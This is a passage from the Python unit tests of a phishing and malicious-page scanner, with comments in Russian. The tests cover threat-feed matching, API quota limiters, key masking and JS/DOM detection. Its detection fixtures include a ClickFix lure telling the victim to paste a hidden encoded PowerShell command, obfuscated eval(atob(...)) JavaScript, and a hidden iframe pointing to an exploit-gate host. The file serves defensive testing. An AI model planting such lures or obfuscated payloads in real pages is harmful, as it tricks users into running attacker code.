            self.assertFalse(mgr.is_tranco_reputable_host("attacker-sub.nytimes.com", "nytimes.com"))
            self.assertFalse(mgr.is_tranco_reputable_host("docs.google.com", "google.com"))
            self.assertFalse(mgr.is_tranco_reputable_host("evil.github.io", "github.io"))

            self.assertEqual(
                mgr.check_threat_feeds(["https://evil-phish-live.org/login"]),
                ("openphish", "https://evil-phish-live.org/login"),
            )
            self.assertEqual(
                mgr.check_threat_feeds(["https://malware-drop.net/payload.exe"]),
                ("urlhaus", "https://malware-drop.net/payload.exe"),
            )

        # 3) Сквозная проверка OpenPhish/URLhaus через execute_scan -> CRITICAL (90+)
        orig_tranco = intel_feeds._tranco_domains
        orig_op = intel_feeds._openphish_urls
        orig_uh = intel_feeds._urlhaus_urls
        try:
            intel_feeds.set_in_memory_feeds(
                tranco_domains={"nytimes.com"},
                openphish_urls={"https://active-openphish-demo.org/auth"},
                urlhaus_urls={"https://active-urlhaus-demo.org/drop"},
            )
            self.assertTrue(is_trusted_hostname("www.nytimes.com"))
            self.assertFalse(is_trusted_hostname("random-sub.nytimes.com"))

            fake_ok_page = FetchResult(
                final_url="https://active-openphish-demo.org/auth",
                status_code=200,
                content_type="text/html; charset=utf-8",
                ip_address="93.184.216.34",
                ssl_valid=True,
                html_text="<html><body><p>Welcome</p></body></html>",
            )
            with patch("backend.main.safe_fetch_page", return_value=fake_ok_page):
                rep_op = asyncio.run(
                    execute_scan(ScanRequest(url="https://active-openphish-demo.org/auth", force_rescan=True))
                )
                self.assertEqual(rep_op.verdict, "CRITICAL")
                self.assertIn("REP_OPENPHISH_MATCH", {f.id for f in rep_op.findings})
        finally:
            intel_feeds._tranco_domains = orig_tranco
            intel_feeds._openphish_urls = orig_op
            intel_feeds._urlhaus_urls = orig_uh

        # 4) Динамическое доверие по возрасту домена (RDAP >= 365 дн. + валидный SSL):
        # 4a. Обычный 3-летний сайт малого бизнеса с формой входа и SPA data-URI -> SAFE (<= 15)
        old_legit_fetch = FetchResult(
            final_url="https://local-clinic-portal.org/login",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            html_text=(
                "<html><head><title>Local Clinic Portal</title></head>"
                "<body><form action='/login'><input type='password'></form>"
                '<script src="data:application/javascript;base64,Y29uc29sZS5sb2coIm9rIik7"></script>'
                "</body></html>"
            ),
            inline_scripts=['video.requestFullScreen();'],
        )
        with patch("backend.main.safe_fetch_page", return_value=old_legit_fetch):
            rep_old_ok = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://local-clinic-portal.org/login",
                        simulated_domain_age_days=1095,
                        force_rescan=True,
                    )
                )
            )
            self.assertEqual(rep_old_ok.verdict, "SAFE")
            self.assertLessEqual(rep_old_ok.risk_score, 15)

        # 4b. Тот же 3-летний сайт, но ВЗЛОМАННЫЙ (содержит ClickFix или Web3-дрейнер) -> CRITICAL (без смягчения!)
        old_hacked_fetch = FetchResult(
            final_url="https://local-clinic-portal.org/promo",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            html_text="<html><body><p>Press Win + R, then Ctrl + V: powershell.exe -w hidden -enc SUVYIA==</p></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=old_hacked_fetch):
            rep_old_hacked = asyncio.run(
                execute_scan(
                    ScanRequest(
                        url="https://local-clinic-portal.org/promo",
                        simulated_domain_age_days=1095,
                        force_rescan=True,
                    )
                )
            )
            self.assertEqual(rep_old_hacked.verdict, "CRITICAL")
            self.assertIn("DOM_CLICKFIX_TEXT_LURE", {f.id for f in rep_old_hacked.findings})

    # =========================================================================
    # 21. Тесты MetaMask Web3-фида, возраста TLS-сертификата и приватных пассивных онлайн-проверок
    # =========================================================================
    def test_metamask_feed_tls_cert_age_and_privacy_safe_online_enrichment(self) -> None:
        from backend.intel_feeds import intel_feeds, parse_metamask_phishing_json
        from backend.reputation import (
            check_domain_reputation,
            is_safe_for_external_reputation_lookup,
            sanitize_url_for_external_api,
        )

        # 1) MetaMask eth-phishing-detect парсинг и сквозной детект
        mm_parsed = parse_metamask_phishing_json(
            '{"blacklist": ["fake-metamask-claim.xyz", "drainer-mint.top", "not a domain"]}'
        )
        self.assertEqual(mm_parsed, ["fake-metamask-claim.xyz", "drainer-mint.top"])

        orig_mm = intel_feeds._metamask_domains
        try:
            intel_feeds.set_in_memory_feeds(metamask_domains={"fake-metamask-claim.xyz"})
            fake_mm_fetch = FetchResult(
                final_url="https://app.fake-metamask-claim.xyz/claim",
                status_code=200,
                content_type="text/html; charset=utf-8",
                ip_address="93.184.216.34",
                ssl_valid=True,
                html_text="<html><body><p>Loading...</p></body></html>",
            )
            with patch("backend.main.safe_fetch_page", return_value=fake_mm_fetch):
                rep_mm = asyncio.run(
                    execute_scan(ScanRequest(url="https://app.fake-metamask-claim.xyz/claim", force_rescan=True))
                )
                self.assertEqual(rep_mm.verdict, "CRITICAL")
                self.assertIn("REP_METAMASK_WEB3_PHISHING", {f.id for f in rep_mm.findings})
        finally:
            intel_feeds._metamask_domains = orig_mm

        # 2) Защита приватности: локальные хосты и секреты в query-параметрах НЕ утекают во внешние API
        for private_host in ("localhost", "printer.local", "wiki.internal", "corp.lan", "192.168.1.10"):
            self.assertFalse(is_safe_for_external_reputation_lookup(private_host))
        self.assertTrue(is_safe_for_external_reputation_lookup("unknown-site.org"))

        sanitized = sanitize_url_for_external_api(
            "https://user:pass@example.org/reset?token=SUPER_SECRET&usp=sharing#section1"
        )
        self.assertEqual(sanitized, "https://example.org/reset")
        self.assertNotIn("SUPER_SECRET", sanitized)
        self.assertNotIn("user:pass", sanitized)

        # 3) Возраст TLS-сертификата (notBefore):
        # 3a. Чистый сайт со свежим автопродлённым Let's Encrypt (12ч) без формы пароля -> SAFE (0 ложных!)
        clean_fresh_cert = FetchResult(
            final_url="https://indie-blog-site.org/post",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            ssl_cert_age_hours=12,
            html_text="<html><body><h1>My Travel Blog</h1><p>Hello world.</p></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=clean_fresh_cert):
            rep_clean_cert = asyncio.run(
                execute_scan(ScanRequest(url="https://indie-blog-site.org/post", force_rescan=True))
            )
            self.assertEqual(rep_clean_cert.verdict, "SAFE")
            self.assertEqual(rep_clean_cert.risk_score, 0)

        # 3b. Недоверенный сайт с формой пароля и свежим сертификатом (12ч) при скрытом RDAP -> DANGEROUS
        phish_fresh_cert = FetchResult(
            final_url="https://fresh-login-portal.org/auth",
            status_code=200,
            content_type="text/html; charset=utf-8",
            ip_address="93.184.216.34",
            ssl_valid=True,
            ssl_cert_age_hours=12,
            html_text="<html><body><form><input type='password'></form></body></html>",
        )
        with patch("backend.main.safe_fetch_page", return_value=phish_fresh_cert):
            rep_phish_cert = asyncio.run(
                execute_scan(ScanRequest(url="https://fresh-login-portal.org/auth", force_rescan=True))
            )
            cert_ids = {f.id for f in rep_phish_cert.findings}
            self.assertIn("NET_FRESH_TLS_CERT", cert_ids)
            self.assertIn("COMPOUND_CREDENTIAL_PHISHING", cert_ids)
            self.assertIn(rep_phish_cert.verdict, {"DANGEROUS", "CRITICAL"})

        # 4) Пассивные онлайн-проверки (VirusTotal + URLScan) запускаются параллельно и не сливают query
        with patch.dict(os.environ, {"VIRUSTOTAL_API_KEY": "demo-vt-key"}, clear=False), patch(
            "backend.reputation._sync_query_rdap_domain_age", return_value=None
        ), patch(
            "backend.reputation._sync_check_virustotal_domain", return_value=(5, 1)
        ) as mock_vt, patch(
            "backend.reputation._sync_check_urlscan_domain", return_value=True
        ) as mock_us:
            rep_online = asyncio.run(
                check_domain_reputation(
                    final_url="https://suspicious-online-target.org/path?secret=123",
                    enable_network_reputation=True,
                )
            )
            online_ids = {f.id for f in rep_online.findings}
            self.assertIn("REP_VIRUSTOTAL_MALICIOUS", online_ids)
            self.assertIn("REP_URLSCAN_MALICIOUS", online_ids)
            # Проверяем, что в VT и URLScan передавался строго домен (без пути и ?secret=123!)
            mock_vt.assert_called_once_with("suspicious-online-target.org", "demo-vt-key")
            mock_us.assert_called_once_with("suspicious-online-target.org", "")

    # =========================================================================
    # 22. Тесты защиты одноразовых ссылок, DNR-блоклиста, устаревания фидов, прав 0600 и единой версии
    # =========================================================================
    def test_one_time_link_protection_dnr_export_staleness_and_version_sync(self) -> None:
        import json
        import stat
        from backend.fetcher import is_one_time_or_sensitive_url, safe_fetch_page
        from backend.intel_feeds import IntelFeedsManager
        from backend.metrics import ScannerMetrics
        from backend.native_host import handle_native_request
        from backend.version import APP_VERSION

        # 1) Единый источник версии: backend/version.py == chrome_extension/manifest.json
        manifest = json.loads(
            (Path(__file__).resolve().parent.parent / "chrome_extension/manifest.json").read_text(encoding="utf-8")
        )
        self.assertEqual(manifest["version"], APP_VERSION)

        # 2) Защита одноразовых ссылок и пропуск повторного GET при наличии rendered_html
        self.assertTrue(is_one_time_or_sensitive_url("https://service.example/reset-password/abc"))
        self.assertTrue(is_one_time_or_sensitive_url("https://service.example/login?token=secret123"))
        self.assertFalse(is_one_time_or_sensitive_url("https://service.example/blog/post-1"))

        with patch("backend.fetcher.async_validate_and_resolve_url") as mock_dns:
            res_skip = asyncio.run(
                safe_fetch_page("https://service.example/login?token=secret123", skip_network_fetch=True)
            )
            self.assertEqual(mock_dns.call_count, 0)
            self.assertIsNone(res_skip.error)

            res_live = asyncio.run(
                safe_fetch_page(
                    "https://service.example/dashboard",
                    rendered_html="<html><body><h1>Live Tab</h1></body></html>",
                    scan_external_scripts=False,
                )
            )
            self.assertEqual(mock_dns.call_count, 0)
            self.assertIn("Live Tab", res_live.html_text)

        # 3) Экспорт DNR-блоклиста исключает UGC и Tranco-домены, а status() сообщает об устаревших фидах
        with tempfile.TemporaryDirectory() as tmpdir:
            mgr = IntelFeedsManager(data_dir=Path(tmpdir))
            mgr.set_in_memory_feeds(
                tranco_domains={"google.com", "github.com"},
                openphish_urls={
                    "https://sites.google.com/view/phish123",
                    "https://dedicated-phish-site.xyz/login",
                },
                metamask_domains={"fake-wallet-drain.top", "docs.google.com"},
            )
            dnr_domains = mgr.export_dnr_blocklist(max_domains=100)
            self.assertIn("dedicated-phish-site.xyz", dnr_domains)
            self.assertIn("fake-wallet-drain.top", dnr_domains)
            self.assertNotIn("sites.google.com", dnr_domains)
            self.assertNotIn("docs.google.com", dnr_domains)

            st = mgr.status()
            self.assertTrue(st["is_stale"])
            self.assertIn("openphish", st["stale_feeds"])

            # 4) Принудительный chmod 0600 на уже существующем 0644 файле аудит-лога
            log_file = Path(tmpdir) / "existing_audit.log"
            log_file.write_text("", encoding="utf-8")
            os.chmod(log_file, 0o644)
            m = ScannerMetrics(log_path=log_file)
            m.record_scan(
                ScanReport(
                    scan_id="perm-test",
                    target_url="https://example.com",
                    final_url="https://example.com",
                    timestamp="2026-11-19T00:00:00Z",
                    risk_score=0,
                    verdict="SAFE",
                    summary="OK",
                    network=NetworkInfo(status_code=200),
                )
            )
            self.assertEqual(stat.S_IMODE(log_file.stat().st_mode), 0o600)

        # 5) Native Host RPC action "dnr_blocklist"
        dnr_resp = asyncio.run(handle_native_request({"id": "dnr1", "action": "dnr_blocklist"}))
        self.assertTrue(dnr_resp["ok"])
        self.assertIsInstance(dnr_resp["data"]["domains"], list)

    # =========================================================================
    # 23. Тесты локального хранилища API-ключей (права 0600, маскировка и Native RPC)
    # =========================================================================
    def test_secrets_store_api_keys_0600_masking_and_native_rpc(self) -> None:
        import stat
        from backend.native_host import handle_native_request
        from backend.secrets_store import ApiSecretsStore

        with tempfile.TemporaryDirectory() as tmpdir:
            keys_file = Path(tmpdir) / "api_keys.json"
            store = ApiSecretsStore(file_path=keys_file)
            store.set_key("virustotal_api_key", "vt_super_secret_key_9988")
            self.assertEqual(stat.S_IMODE(keys_file.stat().st_mode), 0o600)
            self.assertEqual(store.get_key("virustotal_api_key"), "vt_super_secret_key_9988")

            st = store.status()
            self.assertTrue(st["virustotal_api_key"]["configured"])
            self.assertEqual(st["virustotal_api_key"]["masked"], "••••9988")
            # Открытый ключ НИКОГДА не возвращается в status()
            self.assertNotIn("vt_super_secret_key_9988", str(st))

            store.delete_key("virustotal_api_key")
            self.assertFalse(store.status()["virustotal_api_key"]["configured"])

            with self.assertRaises(ValueError):
                store.set_key("unknown_key_id", "abc123")

        # Сквозная проверка через Native Host RPC (изолировано в _TEST_DATA_DIR)
        set_r = asyncio.run(
            handle_native_request(
                {"id": "k1", "action": "set_api_key", "payload": {"key_id": "urlscan_api_key", "value": "us_demo_1234"}}
            )
        )
        self.assertTrue(set_r["ok"])
        self.assertEqual(set_r["data"]["urlscan_api_key"]["masked"], "••••1234")

        del_r = asyncio.run(
            handle_native_request(
                {"id": "k2", "action": "delete_api_key", "payload": {"key_id": "urlscan_api_key"}}
            )
        )
        self.assertTrue(del_r["ok"])
        self.assertFalse(del_r["data"]["urlscan_api_key"]["configured"])

        # Проверка парсера официального CSV URLhaus (recent.csv) и приоритета online-записей
        from backend.intel_feeds import parse_urlhaus_csv_text
        sample_csv = (
            "# URLhaus Database Dump\n"
            "# id,dateadded,url,url_status,last_online,threat,tags,urlhaus_link,reporter\n"
            '"1","2026-11-19","http://offline-old.example/a.exe","offline","","malware_download","","","rep"\n'
            '"2","2026-11-19","https://active-drop.example/b.exe","online","","malware_download","","","rep"\n'
        )
        parsed_uh = parse_urlhaus_csv_text(sample_csv, limit=10)
        self.assertEqual(parsed_uh[0], "https://active-drop.example/b.exe")
        self.assertIn("http://offline-old.example/a.exe", parsed_uh)

    # =========================================================================
    # 24. Тесты лимитера VirusTotal (4/мин, 500/день, 15.5K/мес), 429 и verify_virustotal_key
    # =========================================================================
    def test_virustotal_quota_limiter_and_verify(self) -> None:
        import io
        import json
        import stat
        import urllib.error
        from backend import reputation
        from backend.native_host import handle_native_request
        from backend.reputation import VirusTotalQuotaLimiter

        with tempfile.TemporaryDirectory() as tmpdir:
            qfile = Path(tmpdir) / "vt_quota.json"
            # 1) Минутный лимит (4/мин), суточный (5/день для теста) и месячный (6/мес для теста)
            limiter = VirusTotalQuotaLimiter(
                file_path=qfile,
                per_minute_limit=4,
                daily_limit=5,
                monthly_limit=6,
                minute_window_seconds=60.0,
            )
            t0 = 1795000000.0  # Фиксированный UTC-timestamp
            for i in range(4):
                ok, reason = limiter.try_acquire(now=t0 + i)
                self.assertTrue(ok, f"Request {i+1} should succeed")
                self.assertEqual(reason, "")
            # Права на файл квоты строго 0600
            self.assertEqual(stat.S_IMODE(qfile.stat().st_mode), 0o600)

            # 5-й запрос в ту же минуту блокируется по minute_limit
            ok5, reason5 = limiter.try_acquire(now=t0 + 10)
            self.assertFalse(ok5)
            self.assertEqual(reason5, "minute_limit")

            # Перезагрузка с диска сохраняет счётчики
            reloaded = VirusTotalQuotaLimiter(
                file_path=qfile,
                per_minute_limit=4,
                daily_limit=5,
                monthly_limit=6,
                minute_window_seconds=60.0,
            )
            ok5_r, reason5_r = reloaded.try_acquire(now=t0 + 20)
            self.assertFalse(ok5_r)
            self.assertEqual(reason5_r, "minute_limit")

            # Через 61 секунду минутное окно очищается -> 5-й запрос за день проходит
            ok_after_min, _ = reloaded.try_acquire(now=t0 + 65)
            self.assertTrue(ok_after_min)
            # 6-й запрос за тот же день упирается в daily_limit
            ok_day_cap, reason_day = reloaded.try_acquire(now=t0 + 130)
            self.assertFalse(ok_day_cap)
            self.assertEqual(reason_day, "daily_limit")

            # На следующий UTC-день суточный лимит сбрасывается, 6-й запрос за месяц проходит
            ok_next_day, _ = reloaded.try_acquire(now=t0 + 86400)
            self.assertTrue(ok_next_day)
            # 7-й запрос в том же месяце упирается в monthly_limit
            ok_month_cap, reason_month = reloaded.try_acquire(now=t0 + 86500)
            self.assertFalse(ok_month_cap)
            self.assertEqual(reason_month, "monthly_limit")

            # Через 35 дней (следующий месяц) лимиты снова сбрасываются
            ok_next_month, _ = reloaded.try_acquire(now=t0 + 35 * 86400)
            self.assertTrue(ok_next_month)

            # Cooldown после HTTP 429
            reloaded.note_rate_limited(60.0, now=t0 + 35 * 86400)
            ok_cd, reason_cd = reloaded.try_acquire(now=t0 + 35 * 86400 + 10)
            self.assertFalse(ok_cd)
            self.assertTrue(reason_cd.startswith("cooldown_"))

            # 2) Проверка _sync_check_virustotal_domain: кэш не тратит квоту, 429 не кэшируется
            test_limiter = VirusTotalQuotaLimiter(file_path=Path(tmpdir) / "vt_q2.json")

            class _FakeResp:
                def __init__(self, payload: dict, status: int = 200):
                    self.status = status
                    self._body = json.dumps(payload).encode("utf-8")

                def read(self, _n: int = -1) -> bytes:
                    return self._body

                def __enter__(self):
                    return self

                def __exit__(self, *args):
                    return False

            reputation._VT_CACHE.clear()
            with patch.object(reputation, "vt_quota", test_limiter), patch.object(
                reputation._SAFE_URL_OPENER,
                "open",
                return_value=_FakeResp({"data": {"attributes": {"last_analysis_stats": {"malicious": 4, "suspicious": 1, "harmless": 60}}}}),
            ) as mock_open:
                r1 = reputation._sync_check_virustotal_domain("vt-test-domain.example", "vt-secret-key")
                r2 = reputation._sync_check_virustotal_domain("vt-test-domain.example", "vt-secret-key")
                self.assertEqual(r1, (4, 1))
                self.assertEqual(r2, (4, 1))
                # Второй запрос обслужен из кэша -> ровно 1 сетевой вызов и 1 единица квоты
                self.assertEqual(mock_open.call_count, 1)
                self.assertEqual(test_limiter.status()["day_used"], 1)

            # При HTTP 429 результат None, включается cooldown, а домен НЕ кэшируется
            err_429 = urllib.error.HTTPError(
                "https://www.virustotal.com/api/v3/domains/rate-limited.example",
                429,
                "Too Many Requests",
                hdrs={},
                fp=io.BytesIO(b'{"error":{"message":"Quota exceeded"}}'),
            )
            self.addCleanup(err_429.close)
            with patch.object(reputation, "vt_quota", test_limiter), patch.object(
                reputation._SAFE_URL_OPENER, "open", side_effect=err_429
            ):
                r429 = reputation._sync_check_virustotal_domain("rate-limited.example", "vt-secret-key")
                self.assertIsNone(r429)
                self.assertNotIn("rate-limited.example", reputation._VT_CACHE)
                self.assertGreater(test_limiter.status()["cooldown_remaining_sec"], 0)

            # 3) Проверка verify_virustotal_key + Native Host RPC (test_api_key и get_api_keys_status)
            test_limiter3 = VirusTotalQuotaLimiter(file_path=Path(tmpdir) / "vt_q3.json")
            with patch.object(reputation, "vt_quota", test_limiter3), patch.object(
                reputation._SAFE_URL_OPENER,
                "open",
                return_value=_FakeResp({"data": {"attributes": {"last_analysis_stats": {"malicious": 0, "suspicious": 0, "harmless": 70}}}}),
            ), patch.dict(os.environ, {"VIRUSTOTAL_API_KEY": "vt_live_test_key_5555"}, clear=False):
                rpc_res = asyncio.run(
                    handle_native_request({"id": "vt1", "action": "test_api_key", "payload": {"key_id": "virustotal_api_key"}})
                )
                self.assertTrue(rpc_res["ok"])
                self.assertTrue(rpc_res["data"]["valid"])
                self.assertIn("70 движков", rpc_res["data"]["message"])
                self.assertNotIn("vt_live_test_key_5555", rpc_res["data"]["message"])

                st_res = asyncio.run(handle_native_request({"id": "vt2", "action": "get_api_keys_status", "payload": {}}))
                self.assertTrue(st_res["ok"])
                self.assertEqual(st_res["data"]["virustotal_api_key"]["quota"]["day_used"], 1)
                self.assertEqual(st_res["data"]["virustotal_api_key"]["quota"]["minute_limit"], 4)
                self.assertEqual(st_res["data"]["virustotal_api_key"]["quota"]["day_limit"], 500)
                self.assertEqual(st_res["data"]["virustotal_api_key"]["quota"]["month_limit"], 15500)

    # =========================================================================
    # 25. Тесты лимитера URLScan.io (120/мин, 1000/час, 1000/день), 429/403 и verify_urlscan_key
    # =========================================================================
    def test_urlscan_quota_limiter_and_verify(self) -> None:
        import io
        import json
        import stat
        import urllib.error
        from backend import reputation
        from backend.native_host import handle_native_request
        from backend.reputation import UrlScanQuotaLimiter

        with tempfile.TemporaryDirectory() as tmpdir:
            qfile = Path(tmpdir) / "urlscan_quota.json"
            # 1) Минутный (3/мин), часовой (4/час) и суточный (5/день) лимиты + сохранение на диск
            limiter = UrlScanQuotaLimiter(
                file_path=qfile,
                per_minute_limit=3,
                hourly_limit=4,
                daily_limit=5,
                minute_window_seconds=60.0,
            )
            t0 = 1795003200.0  # 00:00:00 UTC ровного часа
            for i in range(3):
                ok, reason = limiter.try_acquire(now=t0 + i)
                self.assertTrue(ok, f"Request {i+1} should succeed")
                self.assertEqual(reason, "")
            self.assertEqual(stat.S_IMODE(qfile.stat().st_mode), 0o600)

            # 4-й запрос в ту же минуту блокируется по minute_limit
            ok4, reason4 = limiter.try_acquire(now=t0 + 10)
            self.assertFalse(ok4)
            self.assertEqual(reason4, "minute_limit")

            # Перезагрузка с диска сохраняет счётчики
            reloaded = UrlScanQuotaLimiter(
                file_path=qfile,
                per_minute_limit=3,
                hourly_limit=4,
                daily_limit=5,
                minute_window_seconds=60.0,
            )
            ok4_r, reason4_r = reloaded.try_acquire(now=t0 + 20)
            self.assertFalse(ok4_r)
            self.assertEqual(reason4_r, "minute_limit")

            # Через 65 сек минутное окно очищается -> 4-й запрос за час проходит
            ok_after_min, _ = reloaded.try_acquire(now=t0 + 65)
            self.assertTrue(ok_after_min)
            # 5-й запрос за тот же час упирается в hourly_limit
            ok_hour_cap, reason_hour = reloaded.try_acquire(now=t0 + 130)
            self.assertFalse(ok_hour_cap)
            self.assertEqual(reason_hour, "hourly_limit")

            # В следующем UTC-часе часовой счётчик сбрасывается -> 5-й запрос за день проходит
            ok_next_hour, _ = reloaded.try_acquire(now=t0 + 3600)
            self.assertTrue(ok_next_hour)
            # 6-й запрос за тот же день упирается в daily_limit
            ok_day_cap, reason_day = reloaded.try_acquire(now=t0 + 3605)
            self.assertFalse(ok_day_cap)
            self.assertEqual(reason_day, "daily_limit")

            # На следующий UTC-день суточный лимит сбрасывается
            ok_next_day, _ = reloaded.try_acquire(now=t0 + 86400)
            self.assertTrue(ok_next_day)

            # Cooldown после HTTP 429
            reloaded.note_rate_limited(60.0, now=t0 + 86400)
            ok_cd, reason_cd = reloaded.try_acquire(now=t0 + 86410)
            self.assertFalse(ok_cd)
            self.assertTrue(reason_cd.startswith("cooldown_"))

            # 2) Проверка _sync_check_urlscan_domain: кэш HTTP 200 не тратит квоту, 429/403/ошибки НЕ кэшируются
            test_limiter = UrlScanQuotaLimiter(file_path=Path(tmpdir) / "us_q2.json")

            class _FakeResp:
                def __init__(self, payload: dict, status: int = 200):
                    self.status = status
                    self._body = json.dumps(payload).encode("utf-8")

                def read(self, _n: int = -1) -> bytes:
                    return self._body

                def __enter__(self):
                    return self

                def __exit__(self, *args):
                    return False

            reputation._URLSCAN_CACHE.clear()
            malicious_payload = {
                "total": 1,
                "results": [
                    {
                        "page": {"domain": "phish-urlscan.example"},
                        "verdicts": {"overall": {"malicious": True, "score": 100}},
                    }
                ],
            }
            with patch.object(reputation, "urlscan_quota", test_limiter), patch.object(
                reputation._SAFE_URL_OPENER, "open", return_value=_FakeResp(malicious_payload)
            ) as mock_open:
                r1 = reputation._sync_check_urlscan_domain("phish-urlscan.example", "us-secret-key")
                r2 = reputation._sync_check_urlscan_domain("phish-urlscan.example", "us-secret-key")
                self.assertTrue(r1)
                self.assertTrue(r2)
                self.assertEqual(mock_open.call_count, 1)
                self.assertEqual(test_limiter.status()["day_used"], 1)

            # При HTTP 429 результат None, включается cooldown, а домен НЕ кэшируется
            err_429 = urllib.error.HTTPError(
                "https://urlscan.io/api/v1/search/?q=domain%3Arate-limited-us.example&size=5",
                429,
                "Too Many Requests",
                hdrs={},
                fp=io.BytesIO(b'{"message":"Rate limit exceeded"}'),
            )
            self.addCleanup(err_429.close)
            with patch.object(reputation, "urlscan_quota", test_limiter), patch.object(
                reputation._SAFE_URL_OPENER, "open", side_effect=err_429
            ):
                r429 = reputation._sync_check_urlscan_domain("rate-limited-us.example", "")
                self.assertIsNone(r429)
                self.assertNotIn("rate-limited-us.example", reputation._URLSCAN_CACHE)
                self.assertGreater(test_limiter.status()["cooldown_remaining_sec"], 0)

            # При HTTP 403 результат None и домен НЕ кэшируется
            test_limiter_403 = UrlScanQuotaLimiter(file_path=Path(tmpdir) / "us_q403.json")
            err_403 = urllib.error.HTTPError(
                "https://urlscan.io/api/v1/search/?q=domain%3Anew-acc.example&size=5",
                403,
                "Forbidden",
                hdrs={},
                fp=io.BytesIO(b'{"message":"Your account is too new to perform this action"}'),
            )
            self.addCleanup(err_403.close)
            with patch.object(reputation, "urlscan_quota", test_limiter_403), patch.object(
                reputation._SAFE_URL_OPENER, "open", side_effect=err_403
            ):
                r403 = reputation._sync_check_urlscan_domain("new-acc.example", "us_new_acc_key")
                self.assertIsNone(r403)
                self.assertNotIn("new-acc.example", reputation._URLSCAN_CACHE)

                # verify_urlscan_key распознаёт антиспам-карантин 403 и не светит ключ
                ok_new, msg_new = reputation.verify_urlscan_key("us_new_acc_key")
                self.assertFalse(ok_new)
                self.assertIn("карантин", msg_new.lower())
                self.assertNotIn("us_new_acc_key", msg_new)

            # 3) Проверка verify_urlscan_key + Native Host RPC (test_api_key и get_api_keys_status)
            test_limiter3 = UrlScanQuotaLimiter(file_path=Path(tmpdir) / "us_q3.json")
            with patch.object(reputation, "urlscan_quota", test_limiter3), patch.object(
                reputation._SAFE_URL_OPENER,
                "open",
                return_value=_FakeResp({"total": 42, "results": []}),
            ), patch.dict(os.environ, {"URLSCAN_API_KEY": "us_live_test_key_9999"}, clear=False):
                rpc_res = asyncio.run(
                    handle_native_request({"id": "us1", "action": "test_api_key", "payload": {"key_id": "urlscan_api_key"}})
                )
                self.assertTrue(rpc_res["ok"])
                self.assertTrue(rpc_res["data"]["valid"])
                self.assertIn("42 записей", rpc_res["data"]["message"])
                self.assertNotIn("us_live_test_key_9999", rpc_res["data"]["message"])

                st_res = asyncio.run(handle_native_request({"id": "us2", "action": "get_api_keys_status", "payload": {}}))
                self.assertTrue(st_res["ok"])
                self.assertEqual(st_res["data"]["urlscan_api_key"]["quota"]["day_used"], 1)
                self.assertEqual(st_res["data"]["urlscan_api_key"]["quota"]["minute_limit"], 120)
                self.assertEqual(st_res["data"]["urlscan_api_key"]["quota"]["hour_limit"], 1000)
                self.assertEqual(st_res["data"]["urlscan_api_key"]["quota"]["day_limit"], 1000)

    def test_isolated_js_normalization_strict_eval_and_benign_hidden_iframes(self) -> None:
        from backend.analyzers.js_analyzer import analyze_js
        from backend.unpacker import normalize_and_fold_js, unpack_content

        # 1) Изоляция нормализации между скриптами: алиас var r = decodeURIComponent из 1-го скрипта
        #    НЕ должен протекать во 2-й скрипт (как происходило между gtag.js и criteo/ld.js)
        script_a = "var r = decodeURIComponent; console.log(r('hello'));"
        script_b = 'this.queueAndEval(r([{event:"flush"},{event:"setRequestType",type:"beacon"}]));'
        unpack_res = unpack_content("https://example-etf.com/page", "<html></html>", [script_a, script_b])
        js_res = analyze_js(
            html_text="<html></html>",
            scripts_list=[script_a, script_b],
            unpacked_fragments=unpack_res.unpacked_fragments,
            is_trusted_domain=False,
            normalized_scripts=unpack_res.normalized_scripts,
            norm_techniques=unpack_res.techniques_detected,
        )
        self.assertNotIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in js_res.findings})

        # 2) _DYNAMIC_EXEC_RE: регистрозависимость и границы идентификаторов
        benign_calls = [
            "this.queueAndEval(decodeURIComponent(x));",
            "obj.eval(atob(x));",
            "myEval(unescape(x));",
            "customFunction(String.fromCharCode(65));",
        ]
        for code in benign_calls:
            with self.subTest(benign_js=code):
                r = analyze_js("", [code], [], False)
                self.assertNotIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in r.findings})

        malicious_calls = [
            'eval(atob("YWxlcnQoMSk="));',
            "window.eval(decodeURIComponent(payload));",
            "new Function(String.fromCharCode(97, 108, 101, 114, 116));",
            'document.write(unescape("%3Cscript%3E"));',
            'const dec = window.atob; eval(dec("YWxlcnQoMSk="));',
        ]
        for code in malicious_calls:
            with self.subTest(malicious_js=code):
                r = analyze_js("", [code], [], False)
                self.assertIn("JS_DYNAMIC_EXEC_DECODE", {f.id for f in r.findings})

        # 3) _FUNC_CALL_IDENT_RE не переписывает методы объектов (obj.dec(...)) и объявления функций
        norm_method, _ = normalize_and_fold_js("const dec = window.atob; obj.dec('abc'); function dec(x){return x;}")
        self.assertIn("obj.dec('abc')", norm_method)
        self.assertIn("function dec(x)", norm_method)

        # 4) Скрытые <iframe>: GTM <noscript> и same-site не дают ложных срабатываний,
        #    а внешний недоверенный скрытый <iframe> по-прежнему ловится
        benign_iframe_html = """
        <html><body>
          <noscript>
            <iframe src="https://www.googletagmanager.com/ns.html?id=GTM-PH2RKKS8"
                    height="0" width="0" style="display:none;visibility:hidden"></iframe>
          </noscript>
          <iframe src="/silent-refresh.html" style="display:none"></iframe>
          <iframe src="https://challenges.cloudflare.com/turnstile" width="0" height="0"></iframe>
        </body></html>
        """
        dom_benign = analyze_dom("https://example-etf.com/page", benign_iframe_html, [], [], False)
        self.assertNotIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_benign.findings})

        evil_iframe_html = """
        <html><body>
          <iframe src="https://evil-exploit-gate.xyz/load" height="0" width="0" style="display:none"></iframe>
        </body></html>
        """
        dom_evil = analyze_dom("https://example-etf.com/page", evil_iframe_html, [], [], False)
        self.assertIn("DOM_HIDDEN_IFRAME", {f.id for f in dom_evil.findings})

    # =========================================================================
    # 27. Этап 1: устранение 5 источников ложных срабатываний без ослабления детекции
    # =========================================================================
    def test_stage1_false_positive_reduction_without_weakening_detection(self) -> None:
        # 1) Анкета из 14 полей доставки/регистрации НЕ должна срабатывать как DOM_SEED_PHRASE_HARVEST,
        #    а настоящая сетка из 12/24 однородных полей под seed-фразу по-прежнему ловится
        checkout_form_html = """
        <html><body><form action="/checkout" method="POST">
